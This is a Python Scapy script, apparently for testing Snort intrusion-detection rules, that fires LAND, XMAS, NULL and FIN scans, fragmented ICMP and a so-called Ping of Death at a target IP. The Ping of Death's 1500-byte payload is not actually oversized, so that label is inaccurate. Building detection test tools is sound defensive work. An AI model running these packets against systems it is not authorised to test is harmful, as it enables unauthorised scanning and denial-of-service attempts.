#!/usr/bin/env python3
"""
Malformed/Suspicious Packet Generator
For educational and testing purposes only.
Uses Scapy to craft anomalous packets.
"""

import sys
import time

try:
    from scapy.all import *
except ImportError:
    print("Error: Scapy not installed. Run: pip3 install scapy")
    sys.exit(1)

def print_banner():
    print("╔══════════════════════════════════════════════════════════════╗")
    print("║         MALFORMED PACKET ATTACK SIMULATION                  ║")
    print("╚══════════════════════════════════════════════════════════════╝")
    print("")

def land_attack(target):
    """
    LAND Attack: Source IP equals Destination IP
    This confuses the TCP/IP stack
    """
    print("[1/6] LAND Attack (src = dst)...")
    print(f"      Sending packet with src={target}, dst={target}")

    pkt = IP(src=target, dst=target)/TCP(sport=80, dport=80, flags="S")
    send(pkt, verbose=0, count=5)
    print("      [+] LAND Attack packets sent")
    print("")

def ping_of_death(target):
    """
    Ping of Death: Oversized ICMP packet
    """
    print("[2/6] Ping of Death (oversized ICMP)...")
    print("      Sending oversized ICMP packet (1500 bytes payload)")

    pkt = IP(dst=target)/ICMP()/Raw(load="X"*1500)
    send(pkt, verbose=0, count=3)
    print("      [+] Ping of Death packets sent")
    print("")

def xmas_scan(target):
    """
    XMAS Scan: TCP packet with FIN, PSH, URG flags set
    """
    print("[3/6] XMAS Tree Packet (FPU flags)...")
    print("      Sending TCP packet with FIN+PSH+URG flags")

    for port in [22, 80, 443]:
        pkt = IP(dst=target)/TCP(dport=port, flags="FPU")
        send(pkt, verbose=0)
    print("      [+] XMAS packets sent to ports 22, 80, 443")
    print("")

def null_scan(target):
    """
    NULL Scan: TCP packet with no flags set
    """
    print("[4/6] NULL Packet (no flags)...")
    print("      Sending TCP packet with no flags set")

    for port in [22, 80, 443]:
        pkt = IP(dst=target)/TCP(dport=port, flags="")
        send(pkt, verbose=0)
    print("      [+] NULL packets sent to ports 22, 80, 443")
    print("")

def fin_scan(target):
    """
    FIN Scan: TCP packet with only FIN flag
    """
    print("[5/6] FIN Scan Packet...")
    print("      Sending TCP packet with only FIN flag")

    for port in [22, 80, 443]:
        pkt = IP(dst=target)/TCP(dport=port, flags="F")
        send(pkt, verbose=0)
    print("      [+] FIN packets sent to ports 22, 80, 443")
    print("")

def fragment_attack(target):
    """
    Fragment Attack: Send fragmented packets
    """
    print("[6/6] Fragmented Packet Attack...")
    print("      Sending fragmented ICMP packets")

    # Create a large ICMP packet and fragment it
    pkt = IP(dst=target)/ICMP()/Raw(load="Y"*3000)
    frags = fragment(pkt)

    for frag in frags:
        send(frag, verbose=0)

    print(f"      [+] Sent {len(frags)} fragments")
    print("")

def main():
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} <target_ip>")
        print(f"Example: {sys.argv[0]} 172.20.0.20")
        sys.exit(1)

    target = sys.argv[1]

    print_banner()
    print(f"[*] Target: {target}")
    print("[!] Sending malformed/suspicious packets...")
    print("")

    # Run all attacks
    land_attack(target)
    time.sleep(1)

    ping_of_death(target)
    time.sleep(1)

    xmas_scan(target)
    time.sleep(1)

    null_scan(target)
    time.sleep(1)

    fin_scan(target)
    time.sleep(1)

    fragment_attack(target)

    print("╔══════════════════════════════════════════════════════════════╗")
    print("║         MALFORMED PACKET ATTACKS COMPLETE                   ║")
    print("╚══════════════════════════════════════════════════════════════╝")
    print("")
    print("[*] Snort should have detected the following:")
    print("    - LAND Attack (SID: 1000015)")
    print("    - Ping of Death (SID: 1000004)")
    print("    - XMAS Scan (SID: 1000033)")
    print("    - NULL Scan (SID: 1000034)")
    print("    - FIN Scan (SID: 1000032)")
    print("")

if __name__ == "__main__":
    main()
